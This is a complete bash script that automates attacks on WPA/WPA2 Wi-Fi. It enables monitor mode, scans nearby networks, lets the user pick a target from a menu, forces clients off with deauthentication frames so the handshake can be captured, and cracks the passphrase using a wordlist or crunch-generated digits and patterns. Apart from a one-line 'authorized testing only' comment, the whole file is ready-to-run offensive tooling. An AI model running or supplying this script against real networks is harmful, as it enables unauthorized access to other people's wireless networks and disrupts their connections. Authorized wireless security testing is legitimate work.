#!/bin/bash
# WPA/WPA2 handshake capture + cracking (authorized testing only)


# ---------- 0. Dependency check ----------
check_deps() {
    local missing=()
    for cmd in airmon-ng airodump-ng aireplay-ng aircrack-ng dialog crunch; do
        if ! command -v "$cmd" &>/dev/null; then
            missing+=("$cmd")
        fi
    done

    if [ ${#missing[@]} -gt 0 ]; then
        echo "Missing required commands: ${missing[*]}"
        echo ""
        echo "Install with:"
        echo "  sudo pacman -S aircrack-ng dialog crunch"
        echo ""
        read -rp "Attempt to install now? [y/N] " ans
        if [[ "$ans" =~ ^[Yy]$ ]]; then
            sudo pacman -S --noconfirm aircrack-ng dialog crunch
        else
            echo "Aborted. Please install missing packages manually."
            exit 1
        fi
    fi
}

check_deps

IFACE="wlan0"
MON_IFACE="${IFACE}mon"
OUTPUT="capture"

# ---------- 1. Enable monitor mode ----------
sudo airmon-ng check kill
sudo airmon-ng start "$IFACE"

# ---------- 2. Scan networks ----------
sudo timeout 10 airodump-ng "$MON_IFACE" --output-format csv -w scan

# Parse BSSID / ESSID / channel from scan-01.csv (skip header, filter valid lines)
mapfile -t TARGETS < <(
    awk -F',' 'NR>2 && $1 ~ /^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$/ && $14 != "" {
        gsub(/ /,"",$1); gsub(/ /,"",$4); gsub(/^ +| +$/,"",$14);
        print $1 "|" $4 "|" $14
    }' scan-01.csv
)

# ---------- 3. Build arrow menu ----------
MENU_ITEMS=()
for t in "${TARGETS[@]}"; do
    IFS='|' read -r bssid ch essid <<< "$t"
    MENU_ITEMS+=("$bssid" "$essid (ch $ch)")
done

CHOICE=$(dialog --clear --backtitle "WiFi Target Selector" \
    --title "Choose a network to attack" \
    --menu "Use arrow keys, Enter to select" 20 70 12 \
    "${MENU_ITEMS[@]}" 3>&1 1>&2 2>&3)

clear
if [ -z "$CHOICE" ]; then
    echo "Cancelled."
    sudo airmon-ng stop "$MON_IFACE"
    exit 1
fi

# Extract channel for chosen BSSID
CHANNEL=$(awk -F',' -v b="$CHOICE" 'NR>2 {gsub(/ /,"",$1); if ($1==b) {gsub(/ /,"",$4); print $4; exit}}' scan-01.csv)
echo "Target: $CHOICE  Channel: $CHANNEL"

# ---------- 4. Capture handshake ----------
sudo airodump-ng --bssid "$CHOICE" -c "$CHANNEL" -w "$OUTPUT" "$MON_IFACE" &
AIRODUMP_PID=$!
sleep 5
sudo aireplay-ng --deauth 5 -a "$CHOICE" "$MON_IFACE"
sleep 15
sudo kill "$AIRODUMP_PID"

# ---------- 5. Ask: use wordlist or generator? ----------
CRACK_MODE=$(dialog --clear --title "Cracking Method" \
    --menu "How do you want to crack?" 15 50 4 \
    1 "Use existing wordlist file" \
    2 "Generate with crunch (pattern)" \
    3 "Generate with crunch (all digits)" \
    3>&1 1>&2 2>&3)

case "$CRACK_MODE" in
    1)
        WORDLIST=$(dialog --inputbox "Path to wordlist:" 10 60 "/usr/share/wordlists/rockyou.txt" 3>&1 1>&2 2>&3)
        aircrack-ng -w "$WORDLIST" -b "$CHOICE" "${OUTPUT}-01.cap"
        ;;
    2)
        PATTERN=$(dialog --inputbox "crunch pattern (e.g. Acme%%%%):" 10 60 "Acme%%%%" 3>&1 1>&2 2>&3)
        LEN=${#PATTERN}
        crunch "$LEN" "$LEN" -t "$PATTERN" | aircrack-ng -w - -b "$CHOICE" "${OUTPUT}-01.cap"
        ;;
    3)
        LEN=$(dialog --inputbox "Number of digits:" 10 40 "8" 3>&1 1>&2 2>&3)
        crunch "$LEN" "$LEN" 0123456789 | aircrack-ng -w - -b "$CHOICE" "${OUTPUT}-01.cap"
        ;;
esac

# ---------- 6. Cleanup ----------
sudo airmon-ng stop "$MON_IFACE"